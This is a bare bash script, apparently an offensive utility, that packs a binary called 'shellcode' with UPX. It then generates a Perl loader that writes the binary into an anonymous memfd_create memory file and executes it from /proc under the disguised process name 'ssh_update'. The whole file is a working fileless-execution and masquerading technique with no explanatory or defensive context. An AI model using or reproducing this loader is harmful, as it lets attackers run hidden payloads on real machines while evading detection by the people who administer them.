#!/bin/bash
upx -9 shellcode
echo -e "my \$name = \"\";\nmy \$fd = syscall(319, \$name, 1);\nif (-1 == \$fd) {\n\t\tdie \"memfd_create: \$!\";\n}\nopen(my \$FH, '>&='.\$fd) or die \"open: \$!\";\nselect((select(\$FH), \$|=1)[0]);\n"  > shellcode.pl
perl -e '$/=\32;print"print \$FH pack q/H*/, q/".(unpack"H*")."/\ or die qq/write: \$!/;\n"while(<>)' shellcode >> shellcode.pl
echo -e "\nexec {\"/proc/\$$\/fd/\$fd\"} \"ssh_update\" or die \"exec: \$!\";" >> shellcode.pl